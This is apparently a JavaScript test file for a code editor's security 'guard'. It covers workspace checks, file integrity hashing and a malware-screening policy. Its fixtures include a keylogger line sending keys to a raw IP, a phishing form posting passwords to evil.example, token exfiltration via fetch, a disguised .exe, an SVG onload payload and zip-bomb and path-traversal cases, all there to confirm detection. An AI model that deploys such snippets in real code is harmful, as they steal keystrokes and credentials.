const assert = require('assert');
const { run, verdict, inspect, screen } = require('../js/core/guard.js');

(async () => {
    const ok = async () => ({ state: 'ok', text: '' });
    assert.strictEqual(verdict(await run([['a', ok]])), 'All checks passed');
    const broken = await run([['a', ok], ['b', async () => { throw new Error('x'); }]]);
    assert.strictEqual(broken[1].state, 'unchecked');
    assert.strictEqual(verdict(broken), 'Not fully checked', 'a check that cannot run is never green');
    assert.strictEqual(verdict([{ state: 'unchecked' }, { state: 'critical' }]), 'At risk');
    assert.strictEqual(verdict([]), 'Not fully checked');
    const file = (id, parentId, name, content, extra) => Object.assign({ id, parentId, name, type: 'file', content }, extra);
    const states = records => Object.fromEntries(inspect(records).map(r => [r.name, r.state]));
    const healthy = states([file('a', 'root', 'tsconfig.json', '{ // note\n "u": "http://x", "a": [1,], }'), file('b', undefined, 'n.ipynb', '{"cells":[]}')]);
    assert(Object.values(healthy).every(s => s === 'ok'), 'comments and URLs are not damage: ' + JSON.stringify(healthy));
    const sick = states([file('a', 'gone', 'a.json', '{'), file('b', 'root', 'x', ''), file('c', 'root', 'X', ''),
        { id: 'd', parentId: 'e', name: 'd', type: 'folder' }, { id: 'e', parentId: 'd', name: 'e', type: 'folder' }]);
    assert(Object.values(sick).every(s => s === 'warning'), JSON.stringify(sick));
    assert.strictEqual(states([file('a', 'root', 's.json', 'x', { isLocked: true })])['Notebooks and JSON'], 'unchecked');
    const rules = list => screen(list).found.map(f => f.rule);
    assert.deepStrictEqual(rules([file('a', 'root', 'x.js', "fetch(u, { body: localStorage.token })")]), ['P3']);
    assert.deepStrictEqual(rules([file('a', 'root', 'x.js', 'fetch(u)'), file('b', 'root', 'y.md', 'coinhive')]), []);
    assert.deepStrictEqual(rules([file('a', 'root', 'pic.png', 'TVqQAAAA', { encoding: 'base64' })]), ['P4', 'P6']);
    assert.deepStrictEqual(rules([file('a', 'root', 'photo.jpg.exe', '')]), ['P4', 'P6']);
    assert.strictEqual(screen([file('a', 'root', 'x.js', '', { isLocked: true })]).skipped, 1);
    const { changedSince } = require('../js/core/guard.js');
    assert.deepStrictEqual(changedSince([file('a', 'root', 'a', '1'), file('b', 'root', 'b', '2')], [file('a', 'root', 'a', '1'), file('b', 'root', 'b', '3'), file('c', 'root', 'c', '')]).map(r => r.id), ['b', 'c']);
    const { integrity } = require('../js/core/guard.js');
    const { webcrypto, createHash } = require('crypto');
    const env = (body, list) => ({
        subtle: webcrypto.subtle,
        fetch: async () => ({ ok: !!list, json: async () => list }),
        caches: { has: async () => true, open: async () => ({ match: async () => ({ arrayBuffer: async () => new TextEncoder().encode(body) }) }) }
    });
    const list = { version: 'v', files: { '/a.js': createHash('sha256').update('good').digest('hex') } };
    assert.strictEqual((await integrity(env('good', list))).state, 'ok');
    assert.strictEqual((await integrity(env('evil', list))).state, 'critical');
    assert.strictEqual((await integrity(env('good', null))).state, 'unchecked', 'no list is never OK');
    // one sample per policy rule, and ordinary code that must pass
    const verdictFor = (name, content) => screen([file('a', 'root', name, content)]).worst;
    [['a.js', "indexedDB.open('codemini_shield')", 'held'], ['b.js', "top.WorkspaceTrust.disable()", 'held'],
        ['c.js', "document.addEventListener('keydown', e => fetch('http://1.2.3.4/?k=' + e.key))", 'suspicious'],
        ['login.html', '<form action="http://evil.example/s"><input type="password"></form>', 'held'],
        ['d.js', "while(true){fetch('https://victim.example')}", 'suspicious'], ['e.svg', '<svg onload="alert(1)"></svg>', 'suspicious'],
        ['ok.js', "const t = localStorage.getItem('theme'); fetch('/api/data')", 'clean'], ['ok2.js', "window.parent.postMessage(1, '*')", 'clean'],
        ['ok3.js', "while (true) { const x = next(); if (!x) break; }", 'clean'], ['big.js', 'x'.repeat(2000001), 'unchecked']
    ].forEach(([name, content, want]) => assert.strictEqual(verdictFor(name, content), want, name));
    const S = require('../js/core/guard-scan.js');
    assert(S.archive([{ name: 'a', size: 50e6, packed: 1000 }]), 'zip bomb');
    assert(S.archive([{ name: '../a', size: 1, packed: 1 }]), 'path traversal');
    assert.strictEqual(S.archive([{ name: 'a/b.js', size: 10, packed: 9 }]), '');
    const { statusOf } = require('../js/core/guard.js');
    assert.strictEqual(statusOf([{ state: 'ok', essential: true }]), 'Protected');
    assert.strictEqual(statusOf([{ state: 'unchecked', essential: true }]), 'Attention', 'never green while unverified');
    assert.strictEqual(statusOf([{ state: 'unchecked', essential: true, failed: true }]), 'At risk');
    console.log('guard checks passed');
})().catch(e => { console.error(e); process.exit(1); });
